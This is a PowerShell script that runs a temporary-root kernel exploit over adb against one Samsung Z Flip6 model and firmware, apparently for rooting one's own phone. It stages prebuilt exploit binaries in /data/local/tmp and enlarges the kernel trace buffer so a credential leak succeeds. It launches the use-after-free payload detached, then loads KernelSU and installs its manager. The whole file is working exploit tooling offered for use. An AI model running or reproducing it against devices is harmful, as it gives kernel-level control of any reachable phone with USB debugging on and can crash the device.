# Temporary root for SM-F7410 (China Z Flip6) on firmware F7410ZCU4EZL7
# Kernel 6.1.162-android14-11-3610365-abF7410ZCU4EZL7 (One UI 9.0 / Android 17)
# Engine: CVE-2026-98260 (posix-cpu-timers UAF) via RootMyS24-style 98260 payload,
#         retargeted for the 3610365 kernel build (see ezl7\README).
# No bootloader unlock, no flashing: KernelSU is late-loaded after a temporary
# kernel exploit and disappears on reboot.  ASCII only (PowerShell 5.1).

param(
  [int]$IdleSeconds = 150,
  [string]$Adb = ''
)

$ErrorActionPreference = 'Continue'
$here = $PSScriptRoot
$assets = Join-Path $here 'ezl7'
$managerApk = Join-Path $assets 'KernelSU_v3.2.5_32525.apk'

function Find-Adb {
  if ($Adb -and (Test-Path $Adb)) { return $Adb }
  $cmd = Get-Command adb -ErrorAction SilentlyContinue
  if ($cmd) { return $cmd.Source }
  # Fall back to a bundled adb.exe under the user's Downloads (no non-ASCII literal here).
  $roots = @( ($env:USERPROFILE + '\Downloads'), ($env:USERPROFILE + '\Desktop') )
  foreach ($r in $roots) {
    if (Test-Path $r) {
      $hits = Get-ChildItem -Path $r -Filter 'adb.exe' -Recurse -Depth 4 -ErrorAction SilentlyContinue |
        Sort-Object { $_.FullName.Length } |
        Select-Object -First 1
      if ($hits) { return $hits.FullName }
    }
  }
  throw 'adb.exe not found. Pass -Adb <path-to-adb.exe> or add it to PATH.'
}

$ADB = Find-Adb
function Sh([string]$cmd) { return ((& $ADB shell $cmd 2>$null) -join "`n").Trim() }

Write-Host '== waiting for device (unlock the phone, allow USB debugging) =='
$deadline = (Get-Date).AddMinutes(5)
while ($true) {
  $dev = (& $ADB devices 2>$null) -join "`n"
  if ($dev -match '(?m)^(\S+)\s+device$') { break }
  if ((Get-Date) -gt $deadline) { throw 'device not connected' }
  Start-Sleep -Seconds 3
}
& $ADB wait-for-device

$model = Sh 'getprop ro.product.model'
$fw = Sh 'getprop ro.build.version.incremental'
$rel = Sh 'cat /proc/version'
Write-Host "device model=$model firmware=$fw"
if ($rel -notmatch '6\.1\.162-android14-11-3610365-') {
  Write-Host 'ERROR: kernel is not 6.1.162-android14-11-3610365; this payload is calibrated for that build only.' -ForegroundColor Red
  Write-Host $rel
  exit 3
}
if ($model -ne 'SM-F7410') {
  Write-Host "WARNING: this payload was calibrated for SM-F7410 (you are on $model); continuing anyway." -ForegroundColor Yellow
}

# Already rooted?
$id = Sh 'su -c id'
if ($id -match 'uid=0') {
  Write-Host "already rooted: $id" -ForegroundColor Green
  exit 0
}

# Wait for boot to settle.
$deadline = (Get-Date).AddMinutes(3)
while ((Get-Date) -lt $deadline) {
  if ((Sh 'getprop sys.boot_completed') -eq '1') { break }
  Start-Sleep -Seconds 3
}

$bootId = Sh 'cat /proc/sys/kernel/random/boot_id'
$marker = Sh 'cat /data/local/tmp/w/.ezl7_boot_id 2>/dev/null'
if ($bootId -and $marker -eq $bootId) {
  Write-Host ''
  Write-Host 'An exploit attempt already ran on this boot. Reboot the phone, unlock it,' -ForegroundColor Yellow
  Write-Host 'wait ~2 minutes, then run this script again.' -ForegroundColor Yellow
  exit 2
}

# Stage the payload files (persist in /data/local/tmp across reboots, but re-push to be safe).
$files = @(
  @('libtimer', '/data/local/tmp/w/libtimer'),
  @('uhexec', '/data/local/tmp/w/uhexec'),
  @('umh_action.sh', '/data/local/tmp/w/umh_action.sh'),
  @('ksud-32525', '/data/local/tmp/w/ksud'),
  @('ksud-32525', '/data/local/tmp/ksud-s25u-kdp'),
  @('ksud-32525', '/data/local/tmp/.ksud-stage'),
  @('ksud-32525', '/data/local/tmp/samtimer/ksud')
)
Sh 'mkdir -p /data/local/tmp/w /data/local/tmp/samtimer'
foreach ($f in $files) {
  $src = Join-Path $assets $f[0]
  if (-not (Test-Path $src)) { throw "missing asset: $src" }
  & $ADB push $src $f[1] | Out-Null
}
Sh 'chmod 755 /data/local/tmp/w/libtimer /data/local/tmp/w/uhexec /data/local/tmp/w/umh_action.sh /data/local/tmp/w/ksud /data/local/tmp/ksud-s25u-kdp /data/local/tmp/.ksud-stage /data/local/tmp/samtimer/ksud'

# Idle guard: the pselect/timer race is fragile while the system is busy.
$uptime = 0.0
try { $uptime = [double]((Sh 'cat /proc/uptime') -split '\s+')[0] } catch { $uptime = 0 }
if ($uptime -lt $IdleSeconds) {
  $wait = [int]($IdleSeconds - $uptime)
  Write-Host "== idling $wait s for a quiet system =="
  Start-Sleep -Seconds $wait
}

# 64 MB trace ring buffer: without it the cred leak finds no records and fails.
Sh 'echo 65536 > /sys/kernel/tracing/buffer_size_kb'
$buf = Sh 'cat /sys/kernel/tracing/buffer_size_kb'
Write-Host "trace buffer_size_kb=$buf"

Sh "echo '$bootId' > /data/local/tmp/w/.ezl7_boot_id"

Write-Host '== launching 98260 payload (umhpipe) =='
# Do not wait on this adb shell: the detached payload can keep the remote shell busy.
$launch = 'cd /data/local/tmp/w && rm -f run.log umh-kdp.log uhexec.log umh-action.log && setsid ./libtimer umhpipe > run.log 2>&1 < /dev/null & echo launched'
Start-Process -FilePath $ADB -ArgumentList @('shell', $launch) -WindowStyle Hidden
Start-Sleep -Seconds 5

$ok = $false
$deadline = (Get-Date).AddSeconds(120)
while ((Get-Date) -lt $deadline) {
  Start-Sleep -Seconds 4
  $mod = Sh 'grep -ci kernelsu /proc/modules 2>/dev/null'
  if ($mod -match '^[1-9]') { $ok = $true; break }
}

if (-not $ok) {
  Write-Host 'ROOT FAILED (kernelsu module not loaded).' -ForegroundColor Red
  Write-Host 'The phone may reboot by itself after a kernel panic; wait for it to boot, unlock, then run again.' -ForegroundColor Yellow
  Write-Host 'Last log lines:'
  Sh 'tail -8 /data/local/tmp/w/run.log' | Write-Host
  exit 1
}

Write-Host 'KernelSU module is live; installing matching manager if needed.'
$pkgs = Sh 'pm list packages me.weishu.kernelsu'
if ($pkgs -notmatch 'package:me\.weishu\.kernelsu') {
  & $ADB install -r $managerApk 2>&1 | Select-Object -Last 1 | Write-Host
}

$id = ''
for ($i = 0; $i -lt 15; $i++) {
  $id = Sh 'su -c id'
  if ($id -match 'uid=0') { break }
  Start-Sleep -Seconds 2
}
if ($id -match 'uid=0') {
  Write-Host "ROOT OK: $id" -ForegroundColor Green
  Write-Host 'Temporary root: reboot removes it; run this script again after each reboot.'
  Write-Host 'The exploit parks a process holding a kernel page; finish your work and reboot when done.'
  exit 0
} else {
  Write-Host "KernelSU module loaded but su not ready: $id" -ForegroundColor Yellow
  exit 4
}
